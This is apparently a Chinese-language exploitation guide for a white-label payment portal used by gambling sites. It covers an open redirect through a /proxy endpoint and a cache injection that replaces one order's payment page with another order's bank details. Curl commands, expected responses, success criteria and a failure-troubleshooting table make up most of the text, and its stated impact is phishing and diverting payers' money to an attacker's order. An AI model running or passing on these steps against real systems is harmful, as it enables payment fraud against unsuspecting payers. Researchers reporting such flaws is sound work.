# payment.pyopy.com /proxy/<uuid>：开放重定向 + 按 uuid 缓存注入（支付页跨订单替换）

## 0. 组件识别与适用面

- 目标：Pay88 / UNIXSPAY 白标支付门户，支付页域形如 `payment.<vendor>.com`；
  同一套模板在多品牌博彩站复用，**先判这一层，洞通一片**。
- 路由契约：
  - `GET /pay/<uuid>`：付款人看到的正式支付页外壳，内部仅内嵌 `/proxy/<uuid>`（无 `next`）。
  - `GET /proxy/<uuid>?next=<url>`：代理/转发器，服务端去抓 `next` 指向的页面。
  - 下游 provider 页多为 `https://deposit.<随机>.com/bank-account?token=<token>`，**页本身零鉴权，token 即能力**。
- 一句话结论：`/proxy` 只校验 `next` 是不是 https 绝对地址，既不校验站点白名单，
  也不把响应与调用方身份/会话绑定，且按 `uuid` 缓存 —— 同时构成
  ①支付域开放重定向 ②按 uuid 的缓存注入 / 跨订单收款页替换。

## 1. 前置条件

1. 一条本支付门户的**有效订单 uuid**（下单后 `result.url` 里的那一段）。
   博彩站侧的下单接口（GraphQL）返回 `{"result":{"success":true,"url":"https://payment.<vendor>.com/pay/<uuid>"}}`。
   `sessionId`、`amount`、`currency`、`providerMethod`/`provider` 需与账号可用币种一致。
2. （仅做跨订单收款页替换时需要）一条有效的 provider bank-account token：
   下单后向 `payment-detail` 提交 `txtAmount`，从返回/跳转的
   `deposit.<随机>.com/bank-account?token=<token>` 中取。
3. 网络：直连目标，`curl --noproxy '*'`。本地代理会 TLS EOF 或污染判据。

## 2. 判据一：支付域开放重定向（零凭据）

```bash
curl --noproxy '*' -sS -D - \
  "https://payment.<vendor>.com/proxy/<任意有效uuid>?next=https%3A%2F%2Fexample.com%2F"
```

命中形态（HTTP/2 200，约 432B）：

```html
<script>
try { window.open("https://example.com/", '_top'); } catch (e) {}
try { window.parent.postMessage({ type: 'payment_redirect', url: "https://example.com/" }, '*'); } catch (e) {}
try { window.top.location.href = "https://example.com/"; } catch (e) {}
</script>
```

判定要点：
- 代码里出现**你填的域名**，并且是 `_top` / `window.top` 级别跳转 → 顶层窗口被带出支付域。
- 校验边界对照：`next=//example.com`（协议相对）返回
  `400 {"error":"Invalid target URL"}`；即只放行 `https://` 绝对地址，
  **没有任何 host/allowlist 校验**。这一步是区分"真开放重定向"与"参数被忽略"的关键。
- 只回 200 不算数：必须看到 200 **且**正文确实带目标 URL 的跳转语句。

## 3. 判据二：按 uuid 缓存注入（服务端抓取 + 改写）

```bash
UUID=<自己订单的uuid>
TOKEN=<另一条订单的 provider token>
curl --noproxy '*' -sS -D - \
  "https://payment.<vendor>.com/proxy/${UUID}?next=https%3A%2F%2Fdeposit.<provider>%2Fbank-account%3Ftoken%3D${TOKEN}"
```

命中形态：200，返回**被改写后的银行入金页**：
- `value="<金额>"`、`accountNumber=<IBAN>`、`accountName=<户名>`
- 页面内被注入 `const PROXY_BASE = ...` 与 `SESSION_ID = "<uuid>"`
- `<base href>` 被改写为支付域

这证明服务端会去取 `next`（URL 校验失效），并把取回的内容挂到**调用方指定的 uuid** 下。

## 4. 判据三：缓存对任意第三方会话生效（身份零绑定）

```bash
# 4.1 无任何凭据
curl --noproxy '*' -sS -D - "https://payment.<vendor>.com/proxy/${UUID}"

# 4.2 持另一个账号的 Bearer
curl --noproxy '*' -sS -D - -H "Authorization: Bearer <另一账号token>" \
  "https://payment.<vendor>.com/proxy/${UUID}"
```

判定成立需同时满足：
1. 两个请求都 200；
2. 正文与第 3 步注入的内容一致（同一金额、同一收款账户）；
3. 响应头**没有 `Set-Cookie`** —— 缓存不随机，谁打开都是这一份。

再打开 `https://payment.<vendor>.com/pay/${UUID}`：外壳页只内嵌 `/proxy/${UUID}`（不带 next），
所以付款人看到的正式支付页就是被注入的那一份。

## 5. 判据四（辅助）：provider 页本身零鉴权

```bash
curl --noproxy '*' -sS -D - "https://deposit.<provider>/bank-account?token=<任一有效token>"
```

无 Cookie、无 Authorization 也回 200 并渲染金额/IBAN/户名 → token 即能力，
`/proxy` 只是把这份"公开可读"的内容挂到了支付域与指定 uuid 上。

## 6. 影响与定级口径

- ①**可信支付域钓鱼/跳转**：受害者地址栏是 `payment.<vendor>.com`，却被顶层跳到验证者站点，
  用于诱导再次付款或套取卡片信息。单看是 medium。
- ②**支付页/订单页缓存投毒**：用 A 的订单 uuid 注入 C 的 bank-account 页后，
  A 的 `/pay` 链接对任意第三方会话都渲染 C 的入金金额与收款账户 ——
  付款人看到的金额与收款账户与本次下单不一致，钱可能付进攻击者订单名下。
- 限制（如实）：需先持有一条有效订单 uuid；跨订单替换另需一条有效 provider token；
  provider 域与 token 由下单流程动态下发，不是固定路径。

## 7. 常见失败原因

| 现象 | 原因 |
|---|---|
| 400 `{"error":"Invalid target URL"}` | next 不是 `https://` 绝对地址（http、`//`、相对路径都会被拒） |
| 404 / 空页 | uuid 不存在或已过期；重新下一单取新 uuid |
| 页面无金额字段 | provider token 失效，或 next 指向的页面本身不含入金信息 |
| 连接错误 / TLS EOF | 没加 `--noproxy '*'`，流量被本地代理劫持 |
| 200 但正文是原始 provider 页未改写 | 缓存已有该 uuid 的旧内容；换一个未使用过的 uuid 复测 |
